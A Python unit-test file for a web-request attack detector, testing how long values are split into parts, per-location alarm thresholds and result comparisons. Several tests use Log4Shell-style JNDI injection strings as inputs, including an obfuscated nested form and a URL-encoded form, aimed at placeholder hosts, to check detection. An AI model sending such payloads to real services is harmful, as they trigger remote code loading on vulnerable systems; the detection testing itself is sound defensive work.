"""Tests for steps B2 (a threshold for each location) and B3 (long values in parts)."""

import random
import unittest

import numpy as np

import compare_ablations as ca
import model_features as mf
import scoring_runs as sc
import train_model as tm
import value_parts as vp


def spans(value, parts):
    """(start, end) of each part in value, in order (each part is a substring after the one
    before it, or overlaps it)."""
    out, pos = [], 0
    for p in parts:
        i = value.find(p, max(0, pos - len(p)))
        assert i >= 0, p
        out.append((i, i + len(p)))
        pos = i + 1
    return out


class WindowPartsTest(unittest.TestCase):
    def test_short_values_get_no_parts(self):
        for n in (0, 5, vp.LONG_VALUE):
            self.assertEqual(vp.window_parts("x" * n), [])
            self.assertEqual(vp.split_parts("a b;" * (n // 4)), [])

    def test_windows_cover_the_value_with_half_overlap(self):
        rng = random.Random(3)
        for n in (101, 150, 199, 1000, 3250, 3300, 10000, 484442):
            value = "".join(rng.choice("abcdef") for _ in range(n))
            parts = vp.window_parts(value)
            size = vp.part_size(n)
            self.assertLessEqual(len(parts), vp.MAX_PARTS, n)
            sp = spans(value, parts)
            self.assertEqual(sp[0][0], 0)
            self.assertEqual(sp[-1][1], n)
            for (a1, b1), (a2, b2) in zip(sp, sp[1:]):
                self.assertEqual(b1 - a1, size)
                self.assertLessEqual(a2 - a1, size // 2)  # half overlap or more
            self.assertGreaterEqual(size, vp.PART_CHARS)

    def test_a_short_piece_is_complete_in_one_window(self):
        value = "n" * 777
        for start in range(0, 777 - 50, 13):
            piece = value[:start] + "X" * 50 + value[start + 50:]
            self.assertTrue(any("X" * 50 in p for p in vp.window_parts(piece)), start)


class SplitPartsTest(unittest.TestCase):
    COOKIE = ("['ck=nObNwD5O7QaEh6nk9sQhTJlrKrxfNhmx5X-Gdx; Domain=localhost:5000; Expires=Tue, 06 "
              "Dec 2022 18:12:16 GMT', 'session=af81452c-ba24-4a46-9b77-d1c46db10621; Expires=Mon, "
              "21 Nov 2022 18:42:16 GMT']")

    def test_expression_is_a_part_alone(self):
        value = self.COOKIE + "${jndi:ldap://evil.example/a}"
        parts = vp.split_parts(value)
        self.assertIn("${jndi:ldap://evil.example/a}", parts)
        self.assertTrue(all(len(p) <= vp.PART_CHARS for p in parts))

    def test_nested_expression_is_one_part(self):
        value = "document" + "${${lower:j}ndi:${lower:l}dap://x.example/a}" + " ok" * 40
        self.assertIn("${${lower:j}ndi:${lower:l}dap://x.example/a}", vp.split_parts(value))

    def test_open_expression_runs_to_the_end(self):
        value = "a=1&b=2&" * 15 + "${jndi:ldap://x.example/a"
        self.assertEqual(vp.split_parts(value)[-1], "${jndi:ldap://x.example/a")

    def test_parts_follow_the_value_and_join_pieces(self):
        value = "&".join(f"k{i}=v{i}" for i in range(60))
        parts = vp.split_parts(value)
        self.assertGreater(len(parts), 1)
        self.assertTrue(all(len(p) <= vp.PART_CHARS for p in parts))
        sp = spans(value, parts)
        self.assertEqual(sp[0][0], 0)
        self.assertEqual(sp[-1][1], len(value))
        for (_, b1), (a2, _) in zip(sp, sp[1:]):
            self.assertLessEqual(b1, a2)  # no overlap: joined pieces
        self.assertEqual("".join(value[a:b] for a, b in sp).replace("&", ""),
                         value.replace("&", ""))

    def test_many_expressions_keep_the_cap(self):
        value = "x" * 50 + "${a}" * 500
        parts = vp.split_parts(value)
        self.assertLessEqual(len(parts), vp.MAX_PARTS)
        self.assertEqual("".join(parts), value)  # neighbors joined, in order

    def test_kind_codes(self):
        value = "q " * 80
        got = vp.parts(value, ["window", "split"])
        kinds = {k for k, _ in got}
        self.assertEqual(kinds, {vp.KIND["window"], vp.KIND["split"]})
        with self.assertRaises(ValueError):
            vp.parts(value, ["other"])


def random_requests(rng, n=300, long_share=0.2):
    locs = ["query", "cookie", "header", "path", "referer-query"]
    reqs = []
    for _ in range(n):
        fields = []
        for _ in range(rng.randint(0, 5)):
            loc = rng.choice(locs)
            name = rng.choice(["User-Agent", "Host", "X-A"]) if loc == "header" else "k"
            if rng.random() < long_share:
                value = " ".join(rng.choice(["ab", "cd;", "e&f", "${g}"]) for _ in range(60))
            else:
                value = rng.choice(["one", "two", "three", "four", "five5", "s" * rng.randint(0, 9)])
            fields.append([loc, name, value])
        reqs.append(fields)
    return reqs


class EntriesTest(unittest.TestCase):
    def test_same_as_field_table_with_ties(self):
        rng = random.Random(7)
        reqs = random_requests(rng)
        table = tm.FieldTable(reqs, 3, True)
        ent = sc.Entries(table)
        # few different scores, so many ties
        scores = np.array([rng.choice([-1.0, 0.5, 2.0]) for _ in table.pairs])
        best_t, top_t = table.request_scores(scores)
        best_e, top_e = ent.best(scores, ent.use((0, 1)), want_top=True)
        for o in mf.HEADER_OPTIONS:
            self.assertTrue(np.array_equal(best_t[o], best_e[o]), o)
            self.assertTrue(np.array_equal(top_t[o], top_e[o]), o)

    def test_parts_add_entries_and_offsets_per_location(self):
        rng = random.Random(8)
        reqs = random_requests(rng)
        plain = tm.FieldTable(reqs, 3, False)
        table = tm.FieldTable(reqs, 3, False, parts=lambda v: vp.parts(v, ["window", "split"]))
        self.assertTrue(np.all(plain.kind == 0))
        self.assertEqual(int((table.kind == 0).sum()), len(plain.kind))
        self.assertTrue(set(np.unique(table.kind)) <= {0, 2, 3})
        self.assertTrue((table.kind == 2).any() and (table.kind == 3).any())
        ent = sc.Entries(table)
        scores = np.array([rng.gauss(0, 1) for _ in table.pairs])
        off = {o: np.array([rng.gauss(0, 1) for _ in mf.LOCATIONS]) for o in mf.HEADER_OPTIONS}
        use = ent.use((0, 2))
        best = ent.best(scores, use, off)
        for o_i, o in enumerate(mf.HEADER_OPTIONS):
            want = np.full(table.n, tm.NO_FIELD)
            for j in range(len(table.req)):
                if not use[j] or not table.mem[j, o_i]:
                    continue
                loc = table.pairs[table.pid[j]][0]
                v = scores[table.pid[j]] - off[o][mf.LOCATION_INDEX[loc]]
                want[table.req[j]] = max(want[table.req[j]], v)
            self.assertTrue(np.allclose(best[o], want), o)


class LocationThresholdsTest(unittest.TestCase):
    def make(self, n_req=3000, seed=11):
        rng = random.Random(seed)
        # query: many values with low scores; cookie: many values with high scores;
        # referer-query: few values (takes the threshold of all keys)
        reqs, scores = [], {}
        for r in range(n_req):
            reqs.append([["query", "q", f"query-value-{rng.randint(0, 40000)}"],
                         ["cookie", "c", f"cookie-value-{rng.randint(0, 40000)}"],
                         ["referer-query", "r", f"ref-{rng.randint(0, 30)}"]])
        table = tm.FieldTable(reqs, 3, False)
        mean = {"query": -2.0, "cookie": 1.0, "referer-query": 0.0}
        p = np.array([rng.gauss(mean[loc], 1.0) for loc, _ in table.pairs])
        return table, p

    def test_budget_and_equal_share(self):
        table, p = self.make()
        ent = sc.Entries(table)
        use = ent.use((0, 1))
        normal = np.ones(table.n, dtype=bool)
        best, top = ent.best(p, use, want_top=True)
        keys = {o: table.top_keys(top[o]) for o in top}
        one = tm.set_thresholds(best, keys, normal, "distinct")
        fit = sc.fit_location_thresholds(ent, p, use, normal, one, min_keys=500)
        info = fit["distinct"][1]["C"]
        self.assertLessEqual(info["keys_above"], info["keys_budget"])
        self.assertGreater(info["keys_budget"], 0)
        locs = info["locations"]
        self.assertTrue(locs["query"]["own_threshold"] and locs["cookie"]["own_threshold"])
        self.assertFalse(locs["referer-query"]["own_threshold"])
        # the low-scoring location gets a lower threshold than the high-scoring one
        self.assertLess(locs["query"]["threshold"], locs["cookie"]["threshold"])
        # the same share of the keys of each location is above its threshold
        q = info["tail_share"]
        for name in ("query", "cookie"):
            self.assertLessEqual(locs[name]["keys_above"], int(np.floor(locs[name]["keys"] * q)))
        # one threshold: the keys above are mostly cookies; B2 shares them
        self.assertGreater(locs["query"]["keys_above"], 0)
        # method request: 1% of the normal requests at most
        req = fit["request"][1]["C"]
        self.assertLessEqual(req["request_alarms"], int(np.floor(table.n * tm.TARGET_FPR)))
        offsets = fit["request"][0]
        r = ent.best(p, use, offsets)["C"]
        self.assertEqual(int((r > 0).sum()), req["request_alarms"])


class CheckAndCompareTest(unittest.TestCase):
    def results(self):
        row = {"seed": 1, "thresholds": {"request": {"C": 1.0}, "distinct": {"C": 0.5}},
               "request": {"C": {"detection": 0.9}}, "distinct": {"C": {"detection": 0.95}}}
        src = {"original": {"requests": {"normal": 3}, "path_rule": {"detection": 0.1},
                            "seeds": [{"seed": 1, "request": {"C": {"detection": 0.2}},
                                       "distinct": {"C": {"detection": 0.3,
                                                          "per_attack_type": {"xss": 0.4},
                                                          "model_or_rule": {"detection": 0.5}}}}]}}
        return {"validation": [row], "injected-test": [dict(row)],
                "validation_path_rule": {"detection": 0.0},
                "injected-test_path_rule": {"detection": 0.0}, "atrdf": src}

    def test_check_same(self):
        base = self.results()
        self.assertTrue(sc.check_same(base, self.results())["equal"])
        other = self.results()
        other["atrdf"]["original"]["seeds"][0]["distinct"]["C"]["per_attack_type"]["xss"] = 0.41
        check = sc.check_same(base, other)
        self.assertFalse(check["equal"])
        self.assertEqual(check["values_different"], 1)

    def test_type_and_rule_values(self):
        res = self.results()
        self.assertEqual(ca.type_values(res, "atrdf", "original"), {"xss": {1: 0.4}})
        self.assertEqual(ca.type_values(res, "validation", None), {})
        self.assertEqual(ca.rule_values(res, "atrdf", "original", "detection"), {1: 0.5})
        self.assertEqual(ca.seed_values(res, "atrdf", "original", "C", "detection", "request"),
                         {1: 0.2})


class SplitJndiPartsTest(unittest.TestCase):
    def test_only_values_with_an_expression_get_parts(self):
        url = "https://www.example.com/a/b?x=1&y=2&q=${jndi:ldap://h.example/a}&z=" + "a" * 80
        got = vp.parts(url, ["split-jndi"])
        self.assertEqual([p for _, p in got], vp.split_parts(url))
        self.assertTrue(all(k == vp.KIND["split-jndi"] for k, _ in got))
        self.assertIn("${jndi:ldap://h.example/a}", [p for _, p in got])
        self.assertEqual(vp.parts("x=" + "a" * 200, ["split-jndi"]), [])     # no expression
        self.assertEqual(vp.parts("q=${jndi:ldap://h.example/a}", ["split-jndi"]), [])  # short

    def test_expression_after_decoding(self):
        value = "x=%24%7Bjndi:ldap://h.example/a%7D&" + "b" * 120
        self.assertTrue(vp.parts(value, ["split-jndi"]))


if __name__ == "__main__":
    unittest.main()
